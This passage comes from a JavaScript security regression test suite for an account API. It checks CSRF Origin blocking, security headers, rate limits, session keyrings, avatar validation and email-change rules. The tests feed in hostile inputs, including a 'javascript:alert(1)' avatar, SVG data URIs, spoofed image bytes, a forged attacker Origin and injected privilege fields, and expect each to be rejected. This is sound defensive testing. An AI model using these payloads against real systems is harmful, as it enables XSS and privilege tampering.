      // 2.21 CSRF Origin check on cookie-authenticated mutation + 2.38 Baseline security headers
      const csrfBlocked = await req(base, 'POST', '/api/auth/update-profile', { displayName: 'CSRF Hack' }, {
        Cookie: prefA.cookie,
        Origin: 'https://evil-attacker.example'
      });
      const hdrs = csrfBlocked.res.headers;
      record('2.21/2.38', 2,
        csrfBlocked.status === 403 && csrfBlocked.json?.csrfBlocked === true &&
        hdrs.get('x-content-type-options') === 'nosniff' &&
        hdrs.get('x-xss-protection') === '1; mode=block' &&
        hdrs.get('referrer-policy') === 'strict-origin-when-cross-origin' &&
        String(hdrs.get('cache-control') || '').includes('no-store') &&
        hdrs.get('pragma') === 'no-cache' &&
        hdrs.get('expires') === '0' &&
        Boolean(hdrs.get('content-security-policy')),
        'حماية CSRF Origin على الكوكي وترويسات الأمان الأساسية (nosniff / CSP / no-store / Referrer-Policy)',
        `csrf=${csrfBlocked.status}/${csrfBlocked.json?.csrfBlocked}, xcto=${hdrs.get('x-content-type-options')}, csp=${Boolean(hdrs.get('content-security-policy'))}`);
    
      // 6.10 Nested accounts[] honeypot check
      const nestedHpLogin = await req(base, 'POST', '/api/auth/login', {
        identifier: prefA.user.username,
        password: 'StrongPassword#123',
        accounts: [{ username: 'x', hp_website: 'spam_bot' }]
      });
      record('6.10-nested', 6, nestedHpLogin.status === 403 && nestedHpLogin.json?.isBot === true,
        'حظر مصيدة Honeypot المتداخلة داخل مصفوفة accounts[]', `HTTP ${nestedHpLogin.status}`);
    
      // Regression: POST /api/users blocks cross-user overwrite (403), unauth overwrite of passworded account (401), and internal field injection on create
      const crossOverwrite = await req(base, 'POST', '/api/users', { id: prefB.user.id, displayName: 'Hacked B' }, { Cookie: prefA.cookie });
      const unauthOverwrite = await req(base, 'POST', '/api/users', { id: prefB.user.id, displayName: 'Hacked Unauth' });
      const badAvatarUsers = await req(base, 'POST', '/api/users', { id: prefA.user.id, avatar: 'javascript:alert(1)' }, { Cookie: prefA.cookie });
      const injectCreate = await req(base, 'POST', '/api/users', {
        displayName: 'Inject Test',
        username: `inj_${runId}`,
        email: `inj_${runId}@gmail.com`,
        twoFactorSecret: 'JBSWY3DPEHPK3PXP',
        isVerifiedSeller: true,
        trustScore: 9999
      });
      const badUpdateUn = await req(base, 'POST', '/api/users', { id: prefA.user.id, username: 'admin' }, { Cookie: prefA.cookie });
      const spoofVerifiedCreate = await req(base, 'POST', '/api/users', {
        displayName: 'Spoof Verify',
        username: `spv_${runId}`,
        email: `spv_${runId}@gmail.com`,
        password: 'StrongPassword#123',
        isEmailVerified: true
      });
      const prefAReadback = await req(base, 'GET', `/api/users/${encodeURIComponent(prefA.user.id)}`);
      const prefBReadback = await req(base, 'GET', `/api/users/${encodeURIComponent(prefB.user.id)}`);
      const prefAIntact = prefAReadback.status === 200 && prefAReadback.json?.avatar !== 'javascript:alert(1)' && prefAReadback.json?.username === prefA.user.username;
      record('2.37-users-hardening', 2,
        crossOverwrite.status === 403 && !crossOverwrite.json?.isBot && unauthOverwrite.status === 401 && badAvatarUsers.status === 400 &&
        badUpdateUn.status === 400 && String(badUpdateUn.json?.message || '').includes('محجوز للنظام') &&
        prefAIntact &&
        prefBReadback.status === 200 && prefBReadback.json?.displayName === prefB.user.displayName &&
        injectCreate.status === 201 && injectCreate.json?.isVerifiedSeller === false && injectCreate.json?.trustScore === 100 && !injectCreate.json?.twoFactorSecret &&
        spoofVerifiedCreate.status === 201 && spoofVerifiedCreate.json?.isEmailVerified === false,
        'تحصين POST /api/users ضد تعديل حساب الغير وحظر التحديث غير الموثّق وأسماء المستخدمين المحجوزة ومنع حقن الصلاحيات أو تزوير توثيق البريد',
        `cross=${crossOverwrite.status}/bot=${Boolean(crossOverwrite.json?.isBot)}, unauth=${unauthOverwrite.status}, prefAIntact=${prefAIntact}, prefBIntact=${prefBReadback.json?.displayName === prefB.user.displayName}, badAv=${badAvatarUsers.status}, badUn=${badUpdateUn.status}, spoofVer=${spoofVerifiedCreate.json?.isEmailVerified}, seller=${injectCreate.json?.isVerifiedSeller}`);
    
      // 2.33 Keyring (max 8 accounts) & switch-session
      let ringCookie = '';
      const ringUsers = [];
      for (let i = 0; i < 9; i++) {
        const u = await registerApiUser(base, { displayName: `Ring ${i}`, username: `ring${i}_${runId}`, email: `ring${i}_${runId}@gmail.com`, password: 'StrongPassword#123' }, ringCookie ? { Cookie: ringCookie } : {});
        ringUsers.push(u);
        if (u.keyring) ringCookie = mergeCookieHeaders(u.cookie, u.keyring);
      }
      const switchOutOfRing = await req(base, 'POST', '/api/auth/switch-session', { userId: prefB.user.id }, { Cookie: ringCookie });
      const switchKeptResults = [];
      for (let i = 1; i <= 8; i++) {
        switchKeptResults.push(await req(base, 'POST', '/api/auth/switch-session', { userId: ringUsers[i].user.id }, { Cookie: ringCookie }));
      }
      const switchEvicted = await req(base, 'POST', '/api/auth/switch-session', { userId: ringUsers[0].user.id }, { Cookie: ringCookie });
      record('2.33/2.51', 2,
        switchOutOfRing.status === 401 && switchKeptResults.every(r => r.status === 200) && switchEvicted.status === 401,
        'كوكي حلقة الحسابات (sc_keyring بحد أقصى 8 حسابات: إبقاء 1..8 وطرد 0) وتبديل الجلسة الآمن',
        `outside=${switchOutOfRing.status}, kept1..8=${switchKeptResults.map(r => r.status).join(',')}, evicted0=${switchEvicted.status}`);
    
      // 2.34 validate-session device binding
      const devBoundLogin = await req(base, 'POST', '/api/auth/login', { identifier: prefA.user.username, password: 'StrongPassword#123' }, { 'x-device-id': 'bound_dev_1' });
      const devBoundCookie = extractCookie(devBoundLogin.res, 'sc_session');
      const valMatch = await req(base, 'POST', '/api/auth/validate-session', {}, { Cookie: devBoundCookie, 'x-device-id': 'bound_dev_1' });
      const valMismatch = await req(base, 'POST', '/api/auth/validate-session', {}, { Cookie: devBoundCookie, 'x-device-id': 'wrong_dev_2' });
      record('2.34/2.50', 2, valMatch.status === 200 && valMismatch.status === 401 && valMismatch.json?.sessionRevoked === true,
        'ربط معرّف الجهاز (x-device-id) في validate-session', `match=${valMatch.status}, mismatch=${valMismatch.status}`);
    
      // 2.43 / 2.53 / 1.14 resolve-identifier privacy (email hidden for non-owner) & rate limits (15/m user, 25/m IP)
      const riOther = await req(base, 'GET', `/api/auth/resolve-identifier?identifier=${encodeURIComponent(prefB.user.username)}`, undefined, { Cookie: prefA.cookie });
      const riSelf = await req(base, 'GET', `/api/auth/resolve-identifier?identifier=${encodeURIComponent(prefA.user.username)}`, undefined, { Cookie: prefA.cookie });
      const riLoop = [];
      for (let i = 0; i < 16; i++) {
        riLoop.push(await req(base, 'GET', `/api/auth/resolve-identifier?identifier=${encodeURIComponent(prefB.user.username)}`, undefined, { Cookie: prefA.cookie }));
      }
      const riIpHdr = { 'X-Forwarded-For': '198.51.100.14' };
      const riIpLoop = [];
      for (let i = 0; i < 26; i++) {
        riIpLoop.push(await req(base, 'GET', `/api/auth/resolve-identifier?identifier=${encodeURIComponent(prefB.user.username)}`, undefined, riIpHdr));
      }
      const riUserBoundaryOk = riLoop.slice(0, 13).every(r => r.status === 200) && riLoop[13].status === 429 && riLoop[13].json?.rateLimitExceeded === true;
      const riIpBoundaryOk = riIpLoop.slice(0, 25).every(r => r.status === 200) && riIpLoop[25].status === 429 && riIpLoop[25].json?.rateLimitExceeded === true;
      record('1.14/2.43/2.53', 2,
        riOther.status === 200 && !riOther.json?.email && riSelf.status === 200 && riSelf.json?.email === prefA.user.email &&
        riUserBoundaryOk && riIpBoundaryOk,
        'خصوصية resolve-identifier (حجب البريد عن الغير) وحد المعدل 15/دقيقة للمستخدم و25/دقيقة للـ IP',
        `otherEmail=${riOther.json?.email || 'hidden'}, selfEmail=${Boolean(riSelf.json?.email)}, u15=${riLoop[12].status}/u16=${riLoop[13].status}/${riLoop[13].json?.rateLimitExceeded}, ip25=${riIpLoop[24].status}/ip26=${riIpLoop[25].status}/${riIpLoop[25].json?.rateLimitExceeded}`);
    
      // 2.58 Body limits: 1MB rejected on standard route, >1MB allowed on update-profile (up to 5MB)
      const bigStd = await req(base, 'POST', '/api/auth/login', { pad: 'x'.repeat(1024 * 1024 + 5000) });
      const bigProfile = await req(base, 'POST', '/api/auth/update-profile', { displayName: 'BigOk', bio: 'b'.repeat(1024 * 1024 + 2000) }, { Cookie: prefA.cookie });
      const tooBigProfile = await req(base, 'POST', '/api/auth/update-profile', { bio: 'b'.repeat(5 * 1024 * 1024 + 5000) }, { Cookie: prefA.cookie });
      record('2.58-limits', 2, bigStd.status === 413 && bigProfile.status === 200 && tooBigProfile.status === 413,
        'حدود حجم الطلب (1MB قياسي -> 413، update-profile حتى 5MB -> 200 ثم 413)',
        `std=${bigStd.status}, profile1.1MB=${bigProfile.status}, profile5.1MB=${tooBigProfile.status}`);
    
      // 2.30 / 2.37 / 8.14 update-profile avatar URL hardening & username password check
      const uNoPwd = await req(base, 'POST', '/api/auth/update-profile', { username: `newu_${runId}` }, { Cookie: prefA.cookie });
      const badAv1 = await req(base, 'POST', '/api/auth/update-profile', { avatar: 'http://insecure.example/a.png' }, { Cookie: prefA.cookie });
      const badAv2 = await req(base, 'POST', '/api/auth/update-profile', { avatar: 'data:image/svg+xml;base64,PHN2Zz4=' }, { Cookie: prefA.cookie });
      const badAv3 = await req(base, 'POST', '/api/auth/update-profile', { avatar: 'javascript:alert(1)' }, { Cookie: prefA.cookie });
      const badAv4 = await req(base, 'POST', '/api/auth/update-profile', { avatar: `https://example.com/${'a'.repeat(2050)}.png` }, { Cookie: prefA.cookie });
      const badAv5 = await req(base, 'POST', '/api/auth/update-profile', { avatar: 'https://user:pass@example.com/a.png' }, { Cookie: prefA.cookie });
      const validAvatarUrl = 'https://images.unsplash.com/photo-1535713875002-d1d0cf377fde?w=150';
      const goodAv = await req(base, 'POST', '/api/auth/update-profile', { avatar: validAvatarUrl }, { Cookie: prefA.cookie });
      // Valid minimal WebP and AVIF headers (magic bytes) vs spoofed payloads
      const validWebpB64 = Buffer.from('RIFF\x24\x00\x00\x00WEBPVP8 \x18\x00\x00\x00', 'binary').toString('base64');
      const validAvifB64 = Buffer.from('\x00\x00\x00\x1cftypavif\x00\x00\x00\x00avifmif1', 'binary').toString('base64');
      const spoofedB64 = Buffer.from('NOT_A_REAL_IMAGE_PAYLOAD_1234', 'utf8').toString('base64');
      const goodWebpAv = await req(base, 'POST', '/api/auth/update-profile', { avatar: `data:image/webp;base64,${validWebpB64}` }, { Cookie: prefA.cookie });
      const goodAvifAv = await req(base, 'POST', '/api/auth/update-profile', { avatar: `data:image/avif;base64,${validAvifB64}` }, { Cookie: prefA.cookie });
      const badWebpAv = await req(base, 'POST', '/api/auth/update-profile', { avatar: `data:image/webp;base64,${spoofedB64}` }, { Cookie: prefA.cookie });
      const badAvifAv = await req(base, 'POST', '/api/auth/update-profile', { avatar: `data:image/avif;base64,${spoofedB64}` }, { Cookie: prefA.cookie });
      const badPostSvg = await req(base, 'POST', '/api/posts', {
        title: 'svg test',
        description: 'svg test',
        media: [{ id: 'med_svg_test', type: 'image', url: 'data:image/svg+xml;base64,PHN2Zz4=' }]
      }, { Cookie: prefA.cookie });
      const badProdSvg = await req(base, 'POST', '/api/products', {
        title: 'svg prod',
        description: 'svg prod',
        price: 10,
        media: [{ id: 'prod_med_svg_test', type: 'image', url: `data:image/webp;base64,${spoofedB64}` }]
      }, { Cookie: prefA.cookie });
      record('2.30/2.37/8.14', 2,
        uNoPwd.status === 403 && uNoPwd.json?.requiresPassword === true &&
        [badAv1, badAv2, badAv3, badAv4, badAv5, badWebpAv, badAvifAv, badPostSvg, badProdSvg].every(r => r.status === 400) &&
        goodAv.status === 200 && goodAv.json?.user?.avatar === validAvatarUrl &&
        goodWebpAv.status === 200 && goodAvifAv.status === 200,
        'حماية update-profile والوسائط (كلمة السر، قبول WebP/AVIF صالح، رفض SVG والبصمات المزيفة)',
        `noPwd=${uNoPwd.status}, badAv=${[badAv1, badAv2, badAv3, badAv4, badAv5, badWebpAv, badAvifAv, badPostSvg, badProdSvg].map(r => r.status).join(',')}, ok=${goodAv.status}/webp=${goodWebpAv.status}/avif=${goodAvifAv.status}`);
    
      // =========================================================================
      // SECTION 3: Logout, Public Bypass Cookie Cleanup, Keyring Isolation & Logout-All
      // =========================================================================
      const loUser = await registerApiUser(base, { displayName: 'Logout User', username: `lo_${runId}`, email: `lo_${runId}@gmail.com`, password: 'StrongPassword#123' });
      const loDev2 = await req(base, 'POST', '/api/auth/login', { identifier: loUser.user.username, password: 'StrongPassword#123' }, { 'x-device-id': 'lo_dev2' });
      const loDev2Cookie = extractCookie(loDev2.res, 'sc_session');
      await req(base, 'POST', '/api/auth/logout', {}, { Cookie: loUser.cookie });
      const meAfterLo = await req(base, 'GET', '/api/auth/me', undefined, { Cookie: loUser.cookie });
      const pubWithRevoked = await req(base, 'POST', '/api/auth/send-reset-otp', { email: `missing_${runId}@gmail.com` }, { Cookie: loUser.cookie });
      const clearsRevokedCookie = getAllSetCookies(pubWithRevoked.res).some(c => c.startsWith('sc_session=') && c.includes('Max-Age=0'));
      const loAll = await req(base, 'POST', '/api/auth/logout-all', {}, { Cookie: loDev2Cookie });
      const meAfterLoAll = await req(base, 'GET', '/api/auth/me', undefined, { Cookie: loDev2Cookie });
      const rawLoTok = loUser.cookie.split('=').slice(1).join('=');
      const revFileObj = fs.existsSync(path.join(DATA_DIR, 'revoked_tokens.json'))
        ? JSON.parse(fs.readFileSync(path.join(DATA_DIR, 'revoked_tokens.json'), 'utf8'))
        : {};
      const expectedHash = crypto.createHash('sha256').update(rawLoTok).digest('hex');
      record('3.1/3.2/3.6/3.10', 3,
        meAfterLo.status === 401 && pubWithRevoked.status === 200 && clearsRevokedCookie &&
        loAll.status === 200 && meAfterLoAll.status === 401 &&
        Boolean(revFileObj[rawLoTok]) && Boolean(revFileObj[expectedHash]),
        'الإبطال المزدوج (التوكن الخام + SHA-256)، مسح الكوكي الملغى على المسارات العامة، وتسجيل الخروج الشامل',
        `afterLo=${meAfterLo.status}, cleared=${clearsRevokedCookie}, loAll=${loAll.status}, rawRev=${Boolean(revFileObj[rawLoTok])}, hashRev=${Boolean(revFileObj[expectedHash])}`);
    
      // 3.9 Logging out account A from keyring keeps account B valid
      const krA = await registerApiUser(base, { displayName: 'KrA', username: `kra_${runId}`, email: `kra_${runId}@gmail.com`, password: 'StrongPassword#123' });
      const krB = await registerApiUser(base, { displayName: 'KrB', username: `krb_${runId}`, email: `krb_${runId}@gmail.com`, password: 'StrongPassword#123' }, { Cookie: krA.keyring });
      const mergedKr = mergeCookieHeaders(krB.cookie, krB.keyring);
      const loB = await req(base, 'POST', '/api/auth/logout', {}, { Cookie: mergedKr });
      const ringAfterLoB = extractCookie(loB.res, 'sc_keyring');
      const switchToA = await req(base, 'POST', '/api/auth/switch-session', { userId: krA.user.id }, { Cookie: ringAfterLoB });
      const switchToB = await req(base, 'POST', '/api/auth/switch-session', { userId: krB.user.id }, { Cookie: ringAfterLoB });
      const krAMeAfterLoB = await req(base, 'GET', '/api/auth/me', undefined, { Cookie: krA.cookie });
      const krBMeAfterLoB = await req(base, 'GET', '/api/auth/me', undefined, { Cookie: krB.cookie });
      record('3.9', 3, switchToA.status === 200 && switchToB.status === 401 && krAMeAfterLoB.status === 200 && krBMeAfterLoB.status === 401,
        'إزالة الحساب الخارج فقط من حلقة الحسابات (sc_keyring) وإبطال جلسته مع بقاء جلسة الحساب الآخر صالحة',
        `switch=${switchToA.status}/${switchToB.status}, me=${krAMeAfterLoB.status}/${krBMeAfterLoB.status}`);
    
      // =========================================================================
      // SECTION 4: Change Email / Gmail (Validation, Pending Lock, Unverified, Reuse)
      // =========================================================================
      const emA = await registerApiUser(base, { displayName: 'Email A', username: `ema_${runId}`, email: `ema.orig.${runId}@gmail.com`, password: 'StrongPassword#123' });
      const emB = await registerApiUser(base, { displayName: 'Email B', username: `emb_${runId}`, email: `emb_${runId}@gmail.com`, password: 'StrongPassword#123' });
    
      const eBad1 = await req(base, 'POST', '/api/auth/change-email/request-otp', { newEmail: 'x@mailinator.com', password: 'StrongPassword#123' }, { Cookie: emA.cookie });
      const eSame = await req(base, 'POST', '/api/auth/change-email/request-otp', { newEmail: `emaorig${runId}+t@googlemail.com`, password: 'StrongPassword#123' }, { Cookie: emA.cookie });
      const eNoPwdSpoof = await req(base, 'POST', '/api/auth/change-email/request-otp', { newEmail: `ema_new1_${runId}@gmail.com`, isUnverified: false }, { Cookie: emA.cookie });
      const eLitSpace = await req(base, 'POST', '/api/auth/send-email-change-otp', { newEmail: `ema_new1_${runId}@gmail.com`, password: 'StrongPassword#123 ' }, { Cookie: emA.cookie });
      const eDirect = await req(base, 'POST', '/api/users', { id: emA.user.id, email: `ema_hack_${runId}@gmail.com` }, { Cookie: emA.cookie });
      const eDirectProf = await req(base, 'POST', '/api/auth/update-profile', { email: `ema_hack_${runId}@gmail.com` }, { Cookie: emA.cookie });
      record('4.1-4.4/4.26/8.24', 4,
        eBad1.status === 400 && String(eBad1.json?.message || '').includes('المؤقت') &&
        eSame.status === 400 && String(eSame.json?.message || '').includes('مطابق') &&
        eNoPwdSpoof.status === 401 && eNoPwdSpoof.json?.requiresPassword === true && !eNoPwdSpoof.json?.invalidPassword &&
        eLitSpace.status === 401 && eLitSpace.json?.invalidPassword === true &&
        eDirect.status === 403 && eDirect.json?.requiresEmailOtpVerification === true &&
        eDirectProf.status === 400 && eDirectProf.json?.requiresEmailOtpVerification === true,
        'شروط تغيير الإيميل (المؤقت، المكرر/Gmail، تجاهل isUnverified المزور، المطابقة الحرفية لكلمة السر، منع التجاوز المباشر)',
        `bad=${eBad1.status}, same=${eSame.status}, spoof=${eNoPwdSpoof.status}/${eNoPwdSpoof.json?.requiresPassword}/${Boolean(eNoPwdSpoof.json?.invalidPassword)}, space=${eLitSpace.status}/${eLitSpace.json?.invalidPassword}, users=${eDirect.status}/${eDirect.json?.requiresEmailOtpVerification}, prof=${eDirectProf.status}`);
    
      // 4.6 / 4.10 Pending 15-min lock on target email + unverified routes OTP to new email
      const targetNewEmail = `ema.target.${runId}@gmail.com`;
      const eReqOk = await req(base, 'POST', '/api/auth/change-email/request-otp', { newEmail: targetNewEmail, password: 'StrongPassword#123' }, { Cookie: emA.cookie });
      const emCBlocked = await req(base, 'POST', '/api/auth/register-init', { displayName: 'BlockMe', username: `emc_${runId}`, email: `ematarget${runId}@gmail.com`, password: 'StrongPassword#123' }, { 'x-live-test-secret': TEST_SECRET });
      const emBMismatch = await req(base, 'POST', '/api/auth/change-email/confirm', { newEmail: `other_${runId}@gmail.com`, otpCode: eReqOk.json?.devPreviewCode }, { Cookie: emA.cookie });
      const emConfirmOk = await req(base, 'POST', '/api/auth/change-email/confirm', { newEmail: targetNewEmail, otpCode: eReqOk.json?.devPreviewCode }, { Cookie: emA.cookie });
      record('4.6/4.9/4.10/4.12', 4,
        eReqOk.status === 200 && eReqOk.json?.isOldEmail === false && eReqOk.json?.isUnverified === true &&
        emCBlocked.status === 409 && emCBlocked.json?.error === 'EMAIL_EXISTS' &&
        emBMismatch.status === 400 && String(emBMismatch.json?.message || '').includes('لا يطابق') &&
        emConfirmOk.status === 200 && emConfirmOk.json?.retiredOldEmail === emA.user.email && emConfirmOk.json?.user?.email === targetNewEmail,
        'حجز البريد الهدف لمدة 15 دقيقة وتوجيه OTP لغير الموثّق وإرجاع retiredOldEmail',
        `req=${eReqOk.status}, lockB=${emCBlocked.status}/${emCBlocked.json?.error}, mismatch=${emBMismatch.status}, confirm=${emConfirmOk.status}`);
    
      // 4.14 / 4.18 Old email rejected on login, hidden in resolve-identifier, immediately reusable by new user!
      const oldLoginFail = await req(base, 'POST', '/api/auth/login', { identifier: emA.user.email, password: 'StrongPassword#123' });
      const oldResolveHidden = await req(base, 'GET', `/api/auth/resolve-identifier?identifier=${encodeURIComponent(emA.user.email)}`);
      const newLoginOk = await req(base, 'POST', '/api/auth/login', { identifier: targetNewEmail, password: 'StrongPassword#123' });
      // 4.18-reset-old: Retired old email returns identical 200 with NO devPreviewCode (anti-enumeration)
      const rstOldEmail = await req(base, 'POST', '/api/auth/send-reset-otp', { email: emA.user.email }, { 'X-Forwarded-For': '198.51.100.211' });
      const reuseOld = await registerApiUser(base, { displayName: 'Reuser', username: `reuse_${runId}`, email: emA.user.email, password: 'StrongPassword#123' });
      record('4.14/4.18', 4,
        oldLoginFail.status === 401 && oldResolveHidden.status === 404 && newLoginOk.status === 200 && reuseOld.status === 201 &&
        rstOldEmail.status === 200 && rstOldEmail.json?.emailSent === true && !rstOldEmail.json?.devPreviewCode,
        'رفض الدخول بالبريد القديم وإخفاؤه في resolve-identifier وعدم كشف OTP في reset-otp (لحساب غير موثق؛ الموثق المتقاعد في 4.18-reset-old-vs-new) وتحرير القديم فوراً',
        `oldLogin=${oldLoginFail.status}, resolve=${oldResolveHidden.status}, newLogin=${newLoginOk.status}, rstOld=${rstOldEmail.json?.emailSent}/${Boolean(rstOldEmail.json?.devPreviewCode)}, reuse=${reuseOld.status}`);
    
      // 4.12 Verified account changing email -> OTP goes to OLD email, account becomes unverified after change
      const emV = await registerVerifiedApiUser(base, { displayName: 'Verified Em', username: `emv_${runId}`, email: `emv_${runId}@gmail.com`, password: 'StrongPassword#123' });
      const targetEmV2 = `emv2_${runId}@gmail.com`;
      const chgVReq = await req(base, 'POST', '/api/auth/change-email/request-otp', { newEmail: targetEmV2 }, { Cookie: emV.cookie });
      const chgVOk = await req(base, 'POST', '/api/auth/change-email/confirm', { newEmail: targetEmV2, otpCode: chgVReq.json?.devPreviewCode }, { Cookie: emV.cookie });
      record('4.12-ver', 4,
        chgVReq.status === 200 && chgVReq.json?.isOldEmail === true && chgVOk.status === 200 && chgVOk.json?.user?.email === targetEmV2 && chgVOk.json?.user?.isEmailVerified === false,
        'تحوّل الحساب الموثّق إلى غير موثّق بعد تغيير البريد وتوجيه OTP للبريد القديم',
        `req=${chgVReq.status}, isOld=${chgVReq.json?.isOldEmail}, confirm=${chgVOk.status}, emailUpdated=${chgVOk.json?.user?.email === targetEmV2}, verifiedAfter=${chgVOk.json?.user?.isEmailVerified}`);
    
      // 4.8 / 4.19 / 4.21 / 4.22 Email change guards: honeypot, cross-identifier before quota, password required for unverified, confirm 5-fail lockout
      const ecgU = await registerApiUser(base, { displayName: 'EcGuard', username: `ecg_${runId}`, email: `ecg_${runId}@gmail.com`, password: 'Ecg#StrongPass1' });
      const ecgHp = await req(base, 'POST', '/api/auth/send-email-change-otp', { newEmail: `ecg_new_${runId}@gmail.com`, password: 'Ecg#StrongPass1', fax_number: 'bot' }, { Cookie: ecgU.cookie });
      const ecgCrossUid = await req(base, 'POST', '/api/auth/change-email/request-otp', { userId: gBase.user.id, newEmail: `ecg_new_${runId}@gmail.com`, password: 'Ecg#StrongPass1' }, { Cookie: ecgU.cookie });
      const ecgCrossUn = await req(base, 'POST', '/api/auth/change-email/request-otp', { username: gBase.user.username, newEmail: `ecg_new_${runId}@gmail.com`, password: 'Ecg#StrongPass1' }, { Cookie: ecgU.cookie });
      const ecgNoPwd = await req(base, 'POST', '/api/auth/change-email/request-otp', { newEmail: `ecg_new_${runId}@gmail.com` }, { Cookie: ecgU.cookie });
      const ecgValidReq = await req(base, 'POST', '/api/auth/send-email-change-otp', { newEmail: `ecg_new_${runId}@gmail.com`, password: 'Ecg#StrongPass1' }, { Cookie: ecgU.cookie });
      const ecgCooldown = await req(base, 'POST', '/api/auth/send-email-change-otp', { newEmail: `ecg_new2_${runId}@gmail.com`, password: 'Ecg#StrongPass1' }, { Cookie: ecgU.cookie });
      const ecgAttempts = [];
      for (let i = 0; i < 5; i++) {
        ecgAttempts.push(await req(base, 'POST', '/api/auth/verify-email-change', { newEmail: `ecg_new_${runId}@gmail.com`, otpCode: '000000' }, { Cookie: ecgU.cookie }));
      }
      const ecgLockRes = ecgAttempts[4];
      const ecgAfterLock = await req(base, 'POST', '/api/auth/verify-email-change', { newEmail: `ecg_new_${runId}@gmail.com`, otpCode: ecgValidReq.json?.devPreviewCode }, { Cookie: ecgU.cookie });
      record('4.5/4.8/4.19/4.21-4.23', 4,
        ecgHp.status === 403 && ecgHp.json?.isBot === true &&
        ecgCrossUid.status === 403 && !ecgCrossUid.json?.isBot &&
        ecgCrossUn.status === 403 && !ecgCrossUn.json?.isBot &&
        ecgNoPwd.status === 401 && ecgNoPwd.json?.requiresPassword === true &&
        ecgValidReq.status === 200 && ecgCooldown.status === 429 && ecgCooldown.json?.reason === 'COOLDOWN' &&
        ecgAttempts.slice(0, 4).every(r => r.status === 401 && r.json?.invalidOtp === true) &&
        ecgLockRes?.status === 429 && ecgLockRes?.json?.otpLocked === true &&
        ecgAfterLock.status === 429 && ecgAfterLock.json?.otpLocked === true && ecgAfterLock.json?.rateLimitExceeded === true,
        'حماية طلب وتأكيد تغيير البريد (Honeypot، تعارض المعرّفات قبل الكوتا، إلزام كلمة السر، مهلة الانتظار، وقفل 5 أخطاء OTP)',
        `hp=${ecgHp.status}/${ecgHp.json?.isBot}, cross=${ecgCrossUid.status}/${ecgCrossUn.status}, noPwd=${ecgNoPwd.status}, req=${ecgValidReq.status}, cd=${ecgCooldown.status}, attempts=${ecgAttempts.map(r => `${r.status}/${r.json?.invalidOtp ?? r.json?.otpLocked}`).join(',')}, lock5=${ecgLockRes?.status}/${ecgLockRes?.json?.otpLocked}, after=${ecgAfterLock.status}/${ecgAfterLock.json?.otpLocked}/${ecgAfterLock.json?.rateLimitExceeded}`);
    
      // Helper for sequential email-change tests using strictly non-prod authorized test header
      const skipCdHeaders = (cookie) => ({
        Cookie: cookie,
        'x-live-test-secret': TEST_SECRET,
        'x-skip-otp-cooldown': 'true'
      });
      async function changeEmailInstant(cookie, password, nextEmail) {
        const r1 = await req(base, 'POST', '/api/auth/change-email/request-otp', { newEmail: nextEmail, password }, skipCdHeaders(cookie));
        if (r1.status !== 200 || !r1.json?.devPreviewCode) return { ok: false, step: 'req', res: r1 };
        const r2 = await req(base, 'POST', '/api/auth/change-email/confirm', { newEmail: nextEmail, otpCode: r1.json.devPreviewCode }, { Cookie: cookie });
        return { ok: r2.status === 200, step: 'confirm', res: r2 };
      }
    
      // 4.15 Boomerang (A -> B -> A via Gmail dot/+tag alias)
      const bmA = `bm.alpha.${runId}@gmail.com`;
      const bmB = `bm_beta_${runId}@gmail.com`;
      const bmU = await registerApiUser(base, { displayName: 'Boomerang', username: `bmu_${runId}`, email: bmA, password: 'Bm#StrongPassword1' });
      const bmStep1 = await changeEmailInstant(bmU.cookie, 'Bm#StrongPassword1', bmB);
      const bmStep2 = await changeEmailInstant(bmU.cookie, 'Bm#StrongPassword1', `bmalpha${runId}+ret@googlemail.com`);
      record('4.15', 4, bmStep1.ok && bmStep2.ok && bmStep2.res.json?.user?.email === `bmalpha${runId}+ret@googlemail.com`,
        'العودة للبريد الأصلي (Boomerang: A → B → A بصيغة Gmail بديلة دون تعارض)',
        `s1=${bmStep1.res.status}, s2=${bmStep2.res.status}`);
    
      // 3.8 Logout then re-login with username reflects the updated email from server
      const relogOut = await req(base, 'POST', '/api/auth/logout', {}, { Cookie: bmU.cookie });
      const relogIn = await req(base, 'POST', '/api/auth/login', { identifier: bmU.user.username, password: 'Bm#StrongPassword1' });
      record('3.8', 3, relogOut.status === 200 && relogIn.status === 200 && relogIn.json?.user?.email === `bmalpha${runId}+ret@googlemail.com`,
        'عكس البريد الإلكتروني المحدّث تلقائياً عند تسجيل الخروج ثم إعادة الدخول باسم المستخدم',
        `logout=${relogOut.status}, login=${relogIn.status}, email=${relogIn.json?.user?.email}`);
    
      // 4.16 Multi-hop chain (1 -> 2 -> 3 -> 4 -> 5 -> 6 -> 7) & intermediate emails released
      const hopEmails = [1, 2, 3, 4, 5, 6, 7].map(i => `hop${i}_${runId}@gmail.com`);
      const hopU = await registerApiUser(base, { displayName: 'Hopper', username: `hop_${runId}`, email: hopEmails[0], password: 'Hop#StrongPassword1' });
      const hopSteps = [];
      for (let i = 1; i < hopEmails.length; i++) {
        hopSteps.push(await changeEmailInstant(hopU.cookie, 'Hop#StrongPassword1', hopEmails[i]));
      }
      const hopLoginOld = await Promise.all(hopEmails.slice(0, 6).map(em => req(base, 'POST', '/api/auth/login', { identifier: em, password: 'Hop#StrongPassword1' })));
      const hopLoginCur = await req(base, 'POST', '/api/auth/login', { identifier: hopEmails[6], password: 'Hop#StrongPassword1' });
      record('4.16', 4, hopSteps.every(s => s.ok) && hopLoginOld.every(r => r.status === 401) && hopLoginCur.status === 200,
        'سلسلة القفزات المتتالية للبريد (1 → 7) مع رفض كل الوسائط السابقة وقبول النشط',
        `steps=${hopSteps.map(s => s.res.status).join(',')}, old=${hopLoginOld.map(r => r.status).join(',')}, cur=${hopLoginCur.status}`);
    
      // 4.17 Mutual 3-way swap (A <-> B using temp email C) without deadlock
      const swAEm = `swa_${runId}@gmail.com`;
      const swBEm = `swb_${runId}@gmail.com`;
      const swCEm = `swc_${runId}@gmail.com`;
      const swA = await registerApiUser(base, { displayName: 'SwapA', username: `swa_${runId}`, email: swAEm, password: 'Swap#Password1' });
      const swB = await registerApiUser(base, { displayName: 'SwapB', username: `swb_${runId}`, email: swBEm, password: 'Swap#Password2' });
      const sw1 = await changeEmailInstant(swA.cookie, 'Swap#Password1', swCEm);
      const sw2 = await changeEmailInstant(swB.cookie, 'Swap#Password2', swAEm);
      const sw3 = await changeEmailInstant(swA.cookie, 'Swap#Password1', swBEm);
      record('4.17', 4, sw1.ok && sw2.ok && sw3.ok && sw2.res.json?.user?.email === swAEm && sw3.res.json?.user?.email === swBEm,
        'التبديل الثلاثي المتبادل بين حسابين (A↔B عبر C) دون تعارض أو تعليق',
